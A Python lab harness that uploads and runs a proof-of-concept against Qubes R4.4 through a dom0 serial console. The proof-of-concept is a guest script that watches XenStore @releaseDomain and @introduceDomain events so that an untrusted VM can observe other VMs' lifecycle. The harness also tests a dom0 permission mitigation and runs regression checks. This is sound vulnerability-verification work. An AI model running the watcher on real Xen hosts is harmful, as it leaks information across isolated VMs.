import base64, re, socket, sys, time, uuid

SOCK = "/srv/qubes-lab/runs/completion-20261212/ENTRY-XEN-20261217-ver/r44-vm/hvc1.sock"

GUEST_PY = b"""import os, select, struct, sys, time

domids = sys.argv[1:]
stop_file = "/tmp/xs_stop"
if os.path.exists(stop_file):
    os.unlink(stop_file)

fd = os.open("/dev/xen/xenbus", os.O_RDWR)
req_id = 10

def read_msg():
    hdr = b""
    while len(hdr) < 16:
        c = os.read(fd, 16 - len(hdr))
        if not c:
            raise EOFError("xenbus EOF")
        hdr += c
    mtype, rid, tid, mlen = struct.unpack("<IIII", hdr)
    body = b""
    while len(body) < mlen:
        c = os.read(fd, mlen - len(body))
        if not c:
            raise EOFError("xenbus body EOF")
        body += c
    return mtype, rid, tid, body

def send_req(mtype, payload, label):
    global req_id
    req_id += 1
    rid_sent = req_id
    pkt = struct.pack("<IIII", mtype, rid_sent, 0, len(payload)) + payload
    os.write(fd, pkt)
    t_end = time.time() + 5.0
    while time.time() < t_end:
        r, _, _ = select.select([fd], [], [], 0.2)
        if not r:
            continue
        rt, rid, tid, body = read_msg()
        ts = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
        pretty = body.replace(b"\x00", b"|").decode("utf-8", "replace")
        print(f"{ts} [{label}] type={rt} rid={rid} body={pretty}", flush=True)
        if rt != 15 and rid == rid_sent:
            break

send_req(3, b"@releaseDomain\x00", "get_perms_release")
send_req(3, b"@introduceDomain\x00", "get_perms_introduce")
send_req(4, b"@releaseDomain\x00tok_plain\x00", "watch_plain")
send_req(4, b"@releaseDomain\x00tok_depth1\x001\x00", "watch_depth1")
for d in domids:
    send_req(4, f"@releaseDomain/{d}\x00tok_exact_{d}\x00".encode(), f"watch_exact_{d}")
send_req(4, b"@introduceDomain\x00tok_intro\x001\x00", "watch_intro_depth1")
print("READY_WATCHING", flush=True)

t_end = time.time() + 240.0
while time.time() < t_end and not os.path.exists(stop_file):
    r, _, _ = select.select([fd], [], [], 0.2)
    if not r:
        continue
    rt, rid, tid, body = read_msg()
    ts = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
    pretty = body.replace(b"\x00", b"|").decode("utf-8", "replace")
    print(f"{ts} [EVENT] type={rt} rid={rid} body={pretty}", flush=True)

print("WATCHER_DONE", flush=True)
"""

DRIVER_SH = b"""#!/bin/bash
set -euo pipefail
echo "=== R4.4 LIVE FINDING-02 VERIFICATION START $(date -u +%FT%TZ) ==="
echo "hostname=$(hostname) boot_id=$(cat /proc/sys/kernel/random/boot_id)"
echo "release=$(cat /etc/qubes-release)"
rpm -q xen-hypervisor xen-runtime qubes-core-dom0
echo "ksm_run=$(cat /sys/kernel/mm/ksm/run 2>/dev/null || echo na)"
ps -ef | grep -E 'xenstored|oxenstored' | grep -v grep

echo "=== 0. Dom0 XS_GET_PERMS (stock R4.4) ==="
python3 - <<'PY'
import socket, struct
s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect("/run/xenstored/socket")
def req(t, payload):
    s.sendall(struct.pack("<IIII", t, 1, 0, len(payload)) + payload)
    hdr = s.recv(16)
    rt, rid, tid, rlen = struct.unpack("<IIII", hdr)
    body = b""
    while len(body) < rlen:
        body += s.recv(rlen - len(body))
    return rt, body
print("dom0 XS_GET_PERMS(@releaseDomain):", req(3, b"@releaseDomain\x00"))
print("dom0 XS_GET_PERMS(@introduceDomain):", req(3, b"@introduceDomain\x00"))
PY

xl list
WATCH_DOMID=$(xl domid untrusted)
VICTIM_DOMID=$(xl domid vault)
NEXT1=$((VICTIM_DOMID + 1))
NEXT2=$((VICTIM_DOMID + 2))
echo "WATCH_DOMID=$WATCH_DOMID VICTIM_DOMID=$VICTIM_DOMID PREDICT_NEXT=$NEXT1,$NEXT2"

echo "=== 1. Check /dev/xen/xenbus perms and guest kernel inside untrusted ==="
qvm-run --pass-io untrusted 'uname -r; ls -la /dev/xen/xenbus' </dev/null

qvm-run --pass-io -u root untrusted 'pkill -f xs_guest_watch.py 2>/dev/null || true; rm -f /tmp/xs_guest.log /tmp/xs_stop' </dev/null
qvm-run --pass-io -u root untrusted 'cat > /tmp/xs_guest_watch.py' < /root/xs_guest_watch.py
qvm-run --pass-io -u root untrusted "nohup python3 -u /tmp/xs_guest_watch.py $VICTIM_DOMID $NEXT1 $NEXT2 >/tmp/xs_guest.log 2>&1 </dev/null & echo WATCHER_PID=\$!" </dev/null

for i in $(seq 1 25); do
  if qvm-run --pass-io untrusted 'grep -q READY_WATCHING /tmp/xs_guest.log 2>/dev/null' </dev/null; then
    echo "READY at ${i}s"
    break
  fi
  sleep 1
done

echo "=== 2. Initial watcher log inside untrusted (before shutdowns) ==="
qvm-run --pass-io untrusted 'cat /tmp/xs_guest.log' </dev/null

echo "=== 3. Phase A (STOCK R4.4): shutdown unrelated vault (domid=$VICTIM_DOMID, netvm=none) ==="
qvm-shutdown --wait vault
sleep 2
xl list
echo "=== Events inside untrusted after vault shutdown/destroy (STOCK R4.4) ==="
qvm-run --pass-io untrusted 'cat /tmp/xs_guest.log' </dev/null

echo "=== 4. Phase B (STOCK R4.4): start & shutdown unrelated work ==="
qvm-start work
WORK_DOMID=$(xl domid work)
echo "WORK_DOMID=$WORK_DOMID"
qvm-shutdown --wait work
sleep 2
echo "=== Events inside untrusted after work shutdown/destroy (STOCK R4.4) ==="
qvm-run --pass-io untrusted 'cat /tmp/xs_guest.log' </dev/null

echo "=== 5. Phase C (MITIGATION): dom0 XS_SET_PERMS(@releaseDomain, n0) ==="
python3 - <<'PY'
import socket, struct
s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect("/run/xenstored/socket")
def req(t, payload):
    s.sendall(struct.pack("<IIII", t, 1, 0, len(payload)) + payload)
    hdr = s.recv(16)
    rt, rid, tid, rlen = struct.unpack("<IIII", hdr)
    body = b""
    while len(body) < rlen:
        body += s.recv(rlen - len(body))
    return rt, body
print("dom0 XS_SET_PERMS(@releaseDomain, n0):", req(14, b"@releaseDomain\x00n0\x00"))
print("dom0 XS_GET_PERMS(@releaseDomain) after n0:", req(3, b"@releaseDomain\x00"))
PY
sleep 1
qvm-run --pass-io -u root untrusted 'echo "--- MARKER_AFTER_CHMOD_N0 ---" >> /tmp/xs_guest.log' </dev/null

echo "=== 6. Phase D (POST-MITIGATION + NORMAL-USE REGRESSION): start, qvm-run, shutdown vault ==="
qvm-start vault
VAULT2_DOMID=$(xl domid vault)
echo "VAULT2_DOMID=$VAULT2_DOMID"
echo "Regression check vault qrexec/vchan: $(qvm-run --pass-io vault 'id; uname -r' </dev/null)"
echo "Regression check untrusted qrexec/vchan: $(qvm-run --pass-io untrusted 'echo untrusted-vchan-ok' </dev/null)"
qvm-shutdown --wait vault
sleep 2
qvm-run --pass-io -u root untrusted 'touch /tmp/xs_stop' </dev/null
sleep 1
echo "=== Full final watcher log inside untrusted (R4.4) ==="
qvm-run --pass-io untrusted 'cat /tmp/xs_guest.log' </dev/null

echo "=== 7. Stop untrusted cleanly ==="
qvm-shutdown --wait untrusted
echo "=== R4.4 LIVE FINDING-02 VERIFICATION END $(date -u +%FT%TZ) ==="
"""

s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.settimeout(1.5)
s.connect(SOCK)

def drain(t=0.5):
    buf = b""
    end = time.time() + t
    while time.time() < end:
        try:
            c = s.recv(65536)
            if not c: break
            buf += c
        except socket.timeout:
            pass
    return buf

s.sendall(b"\x03\n\x03\nEOF_B64\n\x03\nstty -echo cols 250\n")
drain(1.0)

def upload(path, raw_bytes):
    b64 = base64.b64encode(raw_bytes).decode()
    s.sendall(f"base64 -d > {path} <<'EOF_B64'\n".encode())
    time.sleep(0.05)
    for i in range(0, len(b64), 64):
        s.sendall((b64[i:i+64] + "\n").encode())
        time.sleep(0.015)
    s.sendall(b"EOF_B64\n")
    drain(0.6)

upload("/root/xs_guest_watch.py", GUEST_PY)
upload("/root/run_r44_ver.sh", DRIVER_SH)

tag = uuid.uuid4().hex[:8]
s.sendall(f"chmod +x /root/run_r44_ver.sh; echo B_{tag}; bash /root/run_r44_ver.sh 2>&1; echo E_{tag}_$?\n".encode())
out = b""
end = time.time() + 240.0
pat = re.compile(rb"E_%s_(\d+)" % tag.encode())
while time.time() < end:
    chunk = drain(1.0)
    if chunk:
        out += chunk
    if pat.search(out):
        break
s.close()
txt = out.decode(errors="replace").replace("\r", "")
marker = f"B_{tag}\n"
i = txt.rfind(marker)
body = txt[i + len(marker):] if i >= 0 else txt
print(body.split(f"E_{tag}_")[0].rstrip())
m = re.search(rf"E_{tag}_(\d+)", txt)
sys.exit(int(m.group(1)) if m else 124)
